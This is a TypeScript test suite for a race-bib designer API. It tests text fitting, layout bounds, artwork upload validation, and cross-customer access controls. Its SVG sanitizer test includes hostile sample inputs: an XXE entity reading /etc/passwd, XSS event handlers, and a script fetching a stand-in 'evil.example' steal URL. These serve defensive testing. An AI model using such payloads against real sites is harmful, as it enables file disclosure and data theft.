import crypto from "node:crypto";
import request from "supertest";
import { afterAll, describe, expect, it } from "vitest";
import { createApp } from "../src/app";
import { env } from "../src/config/env";
import type {
  ApiErrorBody,
  DesignerDocument,
  PlaceholderRule,
} from "../src/contracts/domain";
import { getSupabaseAdminClient } from "../src/lib/supabase";
import type { AuthSessionResponse } from "../src/modules/auth/auth.types";
import type {
  CatalogProductDetail,
} from "../src/modules/catalog/catalog.types";
import {
  MAX_ARTWORK_FILE_BYTES,
  processAndUploadArtwork,
  sanitizeSvgContent,
} from "../src/modules/designer/artwork-upload.service";
import { validateDesignerDocumentBounds } from "../src/modules/designer/bounds-validator";
import type {
  ProofPreviewResult,
  SavedDesignView,
  UploadedArtworkResult,
} from "../src/modules/designer/designer.types";
import { fitPlaceholderText } from "../src/modules/designer/fitting.service";

const TEST_TIMEOUT_MS = 60_000;

/** Valid 2x2 RGBA PNG with accurate CRC checksums for magic-byte + IHDR parser testing. */
function buildMinimalValidPng(): Buffer {
  // Valid 1x1 transparent PNG signature + IHDR + IDAT + IEND
  return Buffer.from(
    "89504e470d0a1a0a0000000d494844520000000200000002080600000072b60d240000001449444154789c63600002000000ffff03000006000557bfabd40000000049454e44ae426082",
    "hex"
  );
}

describe("Shared Fitting Solver, Artwork Upload & Saved Designs (Step 4.1)", () => {
  const app = createApp();
  const adminClient = getSupabaseAdminClient();

  const runId = crypto.randomUUID().slice(0, 8);
  const customerAEmail = `designer-a-${runId}@example.com`;
  const customerAPassword = `DesPassA!${runId}99`;
  const customerBEmail = `designer-b-${runId}@example.com`;
  const customerBPassword = `DesPassB!${runId}99`;

  const createdUserIds = new Set<string>();
  const createdOrgIds = new Set<string>();
  const uploadedStoragePaths = new Set<string>();
  const createdDesignIds = new Set<string>();

  let customerAToken = "";
  let customerAId = "";
  let customerBToken = "";
  let uploadedArtworkPathA = "";

  let productId = "";
  let templateId = "";
  let baseWidthMm = 210;
  let baseHeightMm = 148;
  let baseBleedMm = 3;
  let baseSafeMarginMm = 8;
  let baseMaterialKey = "tyvek_105gsm";
  let baseFinishingKeys: string[] = [];
  let templatePlaceholders: PlaceholderRule[] = [];

  afterAll(async () => {
    const designIds = Array.from(createdDesignIds);
    if (designIds.length > 0) {
      await adminClient.from("saved_designs").delete().in("id", designIds);
    }

    const storagePaths = Array.from(uploadedStoragePaths);
    if (storagePaths.length > 0) {
      await adminClient.storage
        .from(env.SUPABASE_BUCKET_ARTWORK_UPLOADS)
        .remove(storagePaths);
    }

    const userIds = Array.from(createdUserIds);
    if (userIds.length > 0) {
      await adminClient.from("saved_designs").delete().in("customer_id", userIds);
      const { data: memberships } = await adminClient
        .from("organization_members")
        .select("organization_id")
        .in("user_id", userIds);

      for (const row of memberships ?? []) {
        if (typeof row.organization_id === "string") {
          createdOrgIds.add(row.organization_id);
        }
      }

      for (const userId of userIds) {
        const { error } = await adminClient.auth.admin.deleteUser(userId);
        if (error) {
          throw new Error(`Failed deleting user ${userId}: ${error.message}`);
        }
      }
    }

    const orgIds = Array.from(createdOrgIds);
    if (orgIds.length > 0) {
      await adminClient.from("organizations").delete().in("id", orgIds);
    }
  }, TEST_TIMEOUT_MS);

  describe("Pure unit tests: deterministic fitting solver & bounds validator", () => {
    it("keeps short names at max_font_size_pt and shrinks/tracks long race names within bounds", () => {
      const shortFit = fitPlaceholderText({
        text: "S. KHAN",
        width_mm: 120,
        height_mm: 24,
        font_family: "Barlow Condensed",
        shrink_to_fit: true,
        min_font_size_pt: 10,
        max_font_size_pt: 28,
        tracking_min_em: -0.04,
        tracking_max_em: 0.08,
        max_lines: 1,
      });

      expect(shortFit.fits).toBe(true);
      expect(shortFit.resolved_font_size_pt).toBe(28);
      expect(shortFit.resolved_tracking_em).toBe(0);
      expect(shortFit.lines).toEqual(["S. KHAN"]);

      const longFit = fitPlaceholderText({
        text: "ALEXANDER MAXIMILIAN MONTGOMERY-FEATHERSTONEHOUGH",
        width_mm: 110,
        height_mm: 20,
        font_family: "Barlow Condensed",
        shrink_to_fit: true,
        min_font_size_pt: 8,
        max_font_size_pt: 28,
        tracking_min_em: -0.05,
        tracking_max_em: 0.08,
        max_lines: 1,
      });

      expect(longFit.fits).toBe(true);
      expect(longFit.resolved_font_size_pt).toBeGreaterThanOrEqual(8);
      expect(longFit.resolved_font_size_pt).toBeLessThan(28);
      expect(longFit.resolved_tracking_em).toBeGreaterThanOrEqual(-0.05);
      expect(longFit.resolved_tracking_em).toBeLessThanOrEqual(0.08);
      expect(longFit.measured_width_mm).toBeLessThanOrEqual(110.01);
    });

    it("flags overflow when even minimum font size & tightest tracking cannot fit bounds", () => {
      const impossible = fitPlaceholderText({
        text: "SUPER ULTRA LONG PARTICIPANT CLUB NAME THAT CANNOT POSSIBLY FIT SINGLE LINE",
        width_mm: 35,
        height_mm: 10,
        font_family: "Inter",
        shrink_to_fit: true,
        min_font_size_pt: 10,
        max_font_size_pt: 24,
        tracking_min_em: -0.04,
        tracking_max_em: 0.04,
        max_lines: 1,
      });

      expect(impossible.fits).toBe(false);
      expect(impossible.resolved_font_size_pt).toBe(10);
      expect(impossible.resolved_tracking_em).toBe(-0.04);
      expect(impossible.overflow_reason).toBeDefined();

      const fixedNoShrink = fitPlaceholderText({
        text: "OVERFLOWING FIXED LABEL",
        width_mm: 25,
        height_mm: 10,
        font_family: "Inter",
        shrink_to_fit: false,
        min_font_size_pt: 8,
        max_font_size_pt: 18,
        tracking_min_em: -0.04,
        tracking_max_em: 0.04,
        max_lines: 1,
      });

      expect(fixedNoShrink.fits).toBe(false);
      expect(fixedNoShrink.resolved_font_size_pt).toBe(18);
    });

    it("detects unrotated and rotated bounding boxes extending outside safe margin", () => {
      const outOfSafeDoc: DesignerDocument = {
        version: 1,
        product_id: "00000000-0000-0000-0000-000000000001",
        template_id: null,
        width_mm: 100,
        height_mm: 100,
        bleed_mm: 3,
        safe_margin_mm: 10,
        elements: [
          {
            id: "rotated-corner",
            type: "logo",
            x_mm: 10,
            y_mm: 10,
            width_mm: 30,
            height_mm: 10,
            rotation_deg: 45,
          },
        ],
      };

      const check = validateDesignerDocumentBounds({ document: outOfSafeDoc });
      expect(check.valid).toBe(false);
      expect(check.violations.some((v) => v.code === "OUT_OF_SAFE_AREA")).toBe(true);
    });

    it("strips script, foreignObject, DOCTYPE, on* handlers, and external href from SVG", () => {
      const dirtySvg = [
        `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`,
        `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="alert('xss')" viewBox="0 0 100 50">`,
        `<script>fetch("https://evil.example/steal")</script>`,
        `<foreignObject width="50" height="50"><div>Bad</div></foreignObject>`,
        `<defs><rect id="box" width="20" height="20" /></defs>`,
        `<use href="#box" x="5" y="5" onclick="evil()" />`,
        `<image xlink:href="https://evil.example/track.png" width="10" height="10" />`,
        `<rect x="10" y="10" width="80" height="30" fill="#ff3e00" />`,
        `</svg>`,
      ].join("");

      const sanitized = sanitizeSvgContent(dirtySvg);
      expect(sanitized).not.toMatch(/<!DOCTYPE/i);
      expect(sanitized).not.toMatch(/<script/i);
      expect(sanitized).not.toMatch(/foreignObject/i);
      expect(sanitized).not.toMatch(/onload=/i);
      expect(sanitized).not.toMatch(/onclick=/i);
      expect(sanitized).not.toContain("evil.example");
      expect(sanitized).toContain('href="#box"');
      expect(sanitized).toContain("<rect");
    });

    it("rejects artwork buffers larger than the 50 MB hard cap with 413 FILE_TOO_LARGE", async () => {
      const oversizedBuffer = Buffer.alloc(MAX_ARTWORK_FILE_BYTES + 1);
      await expect(
        processAndUploadArtwork("00000000-0000-0000-0000-000000000001", {
          originalname: "oversized.png",
          mimetype: "image/png",
          buffer: oversizedBuffer,
        })
      ).rejects.toMatchObject({
        statusCode: 413,
        code: "FILE_TOO_LARGE",
      });
    });
  });

  describe("Authenticated Designer Endpoints Integration", () => {
    it(
      "sets up Customer A, Customer B, and loads seeded product template context",
      async () => {
        const [signupA, signupB, productRes] = await Promise.all([
          request(app).post("/api/v1/auth/signup").send({
            email: customerAEmail,
            password: customerAPassword,
            full_name: "Designer Customer A",
            organization_name: `Org A ${runId}`,
          }),
          request(app).post("/api/v1/auth/signup").send({
            email: customerBEmail,
            password: customerBPassword,
            full_name: "Designer Customer B",
            organization_name: `Org B ${runId}`,
          }),
          request(app).get("/api/v1/products/tyvek-race-bib-numbers"),
        ]);

        expect(signupA.status).toBe(201);
        expect(signupB.status).toBe(201);
        expect(productRes.status).toBe(200);

        const bodyA = signupA.body as AuthSessionResponse;
        const bodyB = signupB.body as AuthSessionResponse;
        customerAId = bodyA.user.id;
        customerAToken = bodyA.session.access_token;
        customerBToken = bodyB.session.access_token;

        createdUserIds.add(bodyA.user.id);
        createdUserIds.add(bodyB.user.id);
        if (bodyA.organization?.id) createdOrgIds.add(bodyA.organization.id);
        if (bodyB.organization?.id) createdOrgIds.add(bodyB.organization.id);

        const productBody = productRes.body as { product: CatalogProductDetail };
        const product = productBody.product;
        productId = product.id;
        baseWidthMm = product.default_width_mm;
        baseHeightMm = product.default_height_mm;
        baseBleedMm = product.division.default_bleed_mm;
        baseSafeMarginMm = product.division.default_safe_margin_mm;
        baseMaterialKey = product.materials[0]?.key ?? "tyvek_105gsm";
        baseFinishingKeys = product.finishing_options[0]?.key
          ? [product.finishing_options[0].key]
          : [];

        const firstTemplate = product.templates[0];
        expect(firstTemplate).toBeDefined();
        if (!firstTemplate) {
          throw new Error("Expected tyvek-race-bib-numbers to have a seeded template");
        }
        templateId = firstTemplate.id;
        templatePlaceholders = firstTemplate.placeholders;
      },
      TEST_TIMEOUT_MS
    );

    it(
      "rejects unauthenticated requests to designer routes with 401",
      async () => {
        const [listRes, previewRes, uploadRes] = await Promise.all([
          request(app).get("/api/v1/designs"),
          request(app).post("/api/v1/designs/preview-proof").send({}),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .attach("file", buildMinimalValidPng(), {
              filename: "logo.png",
              contentType: "image/png",
            }),
        ]);

        expect(listRes.status).toBe(401);
        expect(previewRes.status).toBe(401);
        expect(uploadRes.status).toBe(401);
      },
      TEST_TIMEOUT_MS
    );

    it(
      "POST /api/v1/designs/upload-artwork accepts valid PNG, PDF, AI, and sanitizes dirty SVG in Storage",
      async () => {
        const pdfBuffer = Buffer.from("%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF", "ascii");
        const aiBuffer = Buffer.from(
          "%!PS-Adobe-3.0\n%%Creator: Adobe Illustrator\n%%EOF",
          "ascii"
        );
        const dirtySvgBuffer = Buffer.from(
          `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" viewBox="0 0 100 100"><script>alert(2)</script><foreignObject width="10" height="10"><div/></foreignObject><circle cx="50" cy="50" r="40" fill="#ff3e00"/></svg>`,
          "utf8"
        );

        const [pngRes, pdfRes, aiRes, svgRes] = await Promise.all([
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", buildMinimalValidPng(), {
              filename: "club-crest.png",
              contentType: "image/png",
            }),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", pdfBuffer, {
              filename: "vector-badge.pdf",
              contentType: "application/pdf",
            }),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", aiBuffer, {
              filename: "illustrator-master.ai",
              contentType: "application/postscript",
            }),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", dirtySvgBuffer, {
              filename: "badge-dirty.svg",
              contentType: "image/svg+xml",
            }),
        ]);

        expect(pngRes.status).toBe(201);
        const pngData = (pngRes.body as { data: UploadedArtworkResult }).data;
        expect(pngData.format).toBe("png");
        expect(pngData.storage_path.startsWith(`${customerAId}/`)).toBe(true);
        expect(pngData.dimensions_px).toEqual({ width: 2, height: 2 });
        expect(pngData.signed_url).toBeTruthy();
        uploadedStoragePaths.add(pngData.storage_path);
        uploadedArtworkPathA = pngData.storage_path;

        expect(pdfRes.status).toBe(201);
        const pdfData = (pdfRes.body as { data: UploadedArtworkResult }).data;
        expect(pdfData.format).toBe("pdf");
        uploadedStoragePaths.add(pdfData.storage_path);

        expect(aiRes.status).toBe(201);
        const aiData = (aiRes.body as { data: UploadedArtworkResult }).data;
        expect(aiData.format).toBe("ai");
        uploadedStoragePaths.add(aiData.storage_path);

        expect(svgRes.status).toBe(201);
        const svgData = (svgRes.body as { data: UploadedArtworkResult }).data;
        expect(svgData.format).toBe("svg");
        expect(svgData.sanitized).toBe(true);
        uploadedStoragePaths.add(svgData.storage_path);

        const { data: storedBlob, error: downloadErr } = await adminClient.storage
          .from(env.SUPABASE_BUCKET_ARTWORK_UPLOADS)
          .download(svgData.storage_path);

        expect(downloadErr).toBeNull();
        expect(storedBlob).toBeTruthy();
        if (storedBlob) {
          const storedSvg = await storedBlob.text();
          expect(storedSvg).not.toMatch(/<script/i);
          expect(storedSvg).not.toMatch(/foreignObject/i);
          expect(storedSvg).not.toMatch(/onload/i);
          expect(storedSvg).toContain("<circle");
        }
      },
      TEST_TIMEOUT_MS
    );

    it(
      "POST /api/v1/designs/upload-artwork rejects .exe, .html, and spoofed binary files",
      async () => {
        const [exeRes, spoofedPngRes, htmlRes] = await Promise.all([
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", Buffer.from("MZ\x90\x00\x03\x00\x00\x00", "latin1"), {
              filename: "installer.exe",
              contentType: "application/x-msdownload",
            }),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", Buffer.from("MZ\x90\x00\x03\x00\x00\x00", "latin1"), {
              filename: "fake.png",
              contentType: "image/png",
            }),
          request(app)
            .post("/api/v1/designs/upload-artwork")
            .set("Authorization", `Bearer ${customerAToken}`)
            .attach("file", Buffer.from("<html><body><script>1</script></body></html>", "utf8"), {
              filename: "page.html",
              contentType: "text/html",
            }),
        ]);

        expect(exeRes.status).toBe(400);
        expect((exeRes.body as ApiErrorBody).error.code).toBe("INVALID_ARTWORK_FILE");
        expect(spoofedPngRes.status).toBe(400);
        expect(htmlRes.status).toBe(400);
      },
      TEST_TIMEOUT_MS
    );

    it(
      "POST /api/v1/designs/preview-proof returns SVG + PNG proof and rejects out-of-bounds layouts",
      async () => {
        const validElements = templatePlaceholders.map((p) => {
          if (p.field_type === "logo") {
            return {
              id: `el-${p.key}`,
              type: "logo" as const,
              placeholder_key: p.key,
              x_mm: p.x_mm,
              y_mm: p.y_mm,
              width_mm: p.width_mm,
              height_mm: p.height_mm,
              rotation_deg: p.rotation_deg,
              asset_path: uploadedArtworkPathA,
            };
          }
          return {
            id: `el-${p.key}`,
            type: "variable_text" as const,
            placeholder_key: p.key,
            x_mm: p.x_mm,
            y_mm: p.y_mm,
            width_mm: p.width_mm,
            height_mm: p.height_mm,
            rotation_deg: p.rotation_deg,
            text: p.key.includes("number") ? "1042" : "DIGITAL HEROES MARATHON",
            font_family: p.font_family,
            font_size_pt: p.max_font_size_pt,
            color: p.default_color,
            align: p.align,
          };
        });

        const validDoc: DesignerDocument = {
          version: 1,
          product_id: productId,
          template_id: templateId,
          width_mm: baseWidthMm,
          height_mm: baseHeightMm,
          bleed_mm: baseBleedMm,
          safe_margin_mm: baseSafeMarginMm,
          elements: validElements,
        };

        const previewRes = await request(app)
          .post("/api/v1/designs/preview-proof")
          .set("Authorization", `Bearer ${customerAToken}`)
          .send({
            product_id: productId,
            template_id: templateId,
            configuration: {
              width_mm: baseWidthMm,
              height_mm: baseHeightMm,
              orientation: "landscape",
              material_key: baseMaterialKey,
              finishing_keys: baseFinishingKeys,
              quantity: 100,
            },
            design_json: validDoc,
            uploaded_artwork_path: uploadedArtworkPathA,
            include_png: true,
          });

        expect(previewRes.status).toBe(200);
        const preview = (previewRes.body as { data: ProofPreviewResult }).data;
        expect(preview.preview_svg).toContain("<svg");
        expect(preview.preview_png_data_url).toMatch(/^data:image\/png;base64,/);
        expect(preview.trim_mm).toEqual({ width: baseWidthMm, height: baseHeightMm });

        const invalidDoc: DesignerDocument = {
          ...validDoc,
          elements: [
            ...validElements,
            {
              id: "too-close-to-edge",
              type: "text",
              x_mm: 1,
              y_mm: 1,
              width_mm: 40,
              height_mm: 12,
              rotation_deg: 0,
              text: "BLEEDS OUT",
              font_family: "Inter",
              font_size_pt: 12,
            },
          ],
        };

        const invalidPreviewRes = await request(app)
          .post("/api/v1/designs/preview-proof")
          .set("Authorization", `Bearer ${customerAToken}`)
          .send({
            product_id: productId,
            template_id: templateId,
            configuration: {
              width_mm: baseWidthMm,
              height_mm: baseHeightMm,
              orientation: "landscape",
              material_key: baseMaterialKey,
              finishing_keys: baseFinishingKeys,
              quantity: 100,
            },
            design_json: invalidDoc,
          });

        expect(invalidPreviewRes.status).toBe(400);
        expect((invalidPreviewRes.body as ApiErrorBody).error.code).toBe(
          "DESIGN_BOUNDS_INVALID"
        );
      },
      TEST_TIMEOUT_MS
    );

    it(
      "supports full Saved Designs CRUD for owner and isolates cross-customer access with 403",
      async () => {
        const doc: DesignerDocument = {
          version: 1,
          product_id: productId,
          template_id: templateId,
          width_mm: baseWidthMm,
          height_mm: baseHeightMm,
          bleed_mm: baseBleedMm,
          safe_margin_mm: baseSafeMarginMm,
          elements: templatePlaceholders.map((p) =>
            p.field_type === "logo"
              ? {
                  id: `el-${p.key}`,
                  type: "logo" as const,
                  placeholder_key: p.key,
                  x_mm: p.x_mm,
                  y_mm: p.y_mm,
                  width_mm: p.width_mm,
                  height_mm: p.height_mm,
                  rotation_deg: p.rotation_deg,
                  asset_path: uploadedArtworkPathA,
                }
              : {
                  id: `el-${p.key}`,
                  type: "variable_text" as const,
                  placeholder_key: p.key,
                  x_mm: p.x_mm,
                  y_mm: p.y_mm,
                  width_mm: p.width_mm,
                  height_mm: p.height_mm,
                  rotation_deg: p.rotation_deg,
                  text: p.key.includes("number") ? "409" : "LONDON TRIATHLON CLUB",
                  font_family: p.font_family,
                  font_size_pt: p.max_font_size_pt,
                  color: p.default_color,
                  align: p.align,
                }
          ),
        };

        const config = {
          width_mm: baseWidthMm,
          height_mm: baseHeightMm,
          orientation: "landscape" as const,
          material_key: baseMaterialKey,
          finishing_keys: baseFinishingKeys,
          quantity: 50,
        };

        // Customer A creates saved design
        const createRes = await request(app)
          .post("/api/v1/designs")
          .set("Authorization", `Bearer ${customerAToken}`)
          .send({
            product_id: productId,
            template_id: templateId,
            name: "Club Marathon Bib 2026",
            configuration: config,
            design_json: doc,
            uploaded_artwork_path: uploadedArtworkPathA,
          });

        expect(createRes.status).toBe(201);
        const created = (createRes.body as { data: SavedDesignView }).data;
        expect(created.name).toBe("Club Marathon Bib 2026");
        expect(created.customer_id).toBe(customerAId);
        expect(created.uploaded_artwork_signed_url).toBeTruthy();
        createdDesignIds.add(created.id);

        // Customer A lists designs and retrieves by ID
        const listRes = await request(app)
          .get("/api/v1/designs")
          .set("Authorization", `Bearer ${customerAToken}`);
        expect(listRes.status).toBe(200);
        const listed = (listRes.body as { data: SavedDesignView[] }).data;
        expect(listed.some((d) => d.id === created.id)).toBe(true);

        const getRes = await request(app)
          .get(`/api/v1/designs/${created.id}`)
          .set("Authorization", `Bearer ${customerAToken}`);
        expect(getRes.status).toBe(200);

        // Customer B is isolated: cannot list, read, patch, delete, or reference A's artwork
        const [listB, getB, patchB, delB, stealArtworkRes] = await Promise.all([
          request(app)
            .get("/api/v1/designs")
            .set("Authorization", `Bearer ${customerBToken}`),
          request(app)
            .get(`/api/v1/designs/${created.id}`)
            .set("Authorization", `Bearer ${customerBToken}`),
          request(app)
            .patch(`/api/v1/designs/${created.id}`)
            .set("Authorization", `Bearer ${customerBToken}`)
            .send({ name: "Hijacked Name" }),
          request(app)
            .delete(`/api/v1/designs/${created.id}`)
            .set("Authorization", `Bearer ${customerBToken}`),
          request(app)
            .post("/api/v1/designs")
            .set("Authorization", `Bearer ${customerBToken}`)
            .send({
              product_id: productId,
              template_id: templateId,
              name: "Customer B Design",
              configuration: config,
              design_json: doc,
              uploaded_artwork_path: uploadedArtworkPathA,
            }),
        ]);

        expect(listB.status).toBe(200);
        expect(
          (listB.body as { data: SavedDesignView[] }).data.some(
            (d) => d.id === created.id
          )
        ).toBe(false);
        expect(getB.status).toBe(403);
        expect(patchB.status).toBe(403);
        expect(delB.status).toBe(403);
        expect(stealArtworkRes.status).toBe(403);

        // Customer A updates name cleanly
        const patchRes = await request(app)
          .patch(`/api/v1/designs/${created.id}`)
          .set("Authorization", `Bearer ${customerAToken}`)
          .send({ name: "Club Marathon Bib v2" });
        expect(patchRes.status).toBe(200);
        expect((patchRes.body as { data: SavedDesignView }).data.name).toBe(
          "Club Marathon Bib v2"
        );

        // Customer A deletes saved design
        const deleteRes = await request(app)
          .delete(`/api/v1/designs/${created.id}`)
          .set("Authorization", `Bearer ${customerAToken}`);
        expect(deleteRes.status).toBe(200);

        const afterDeleteGet = await request(app)
          .get(`/api/v1/designs/${created.id}`)
          .set("Authorization", `Bearer ${customerAToken}`);
        expect(afterDeleteGet.status).toBe(404);
      },
      TEST_TIMEOUT_MS
    );
  });
});
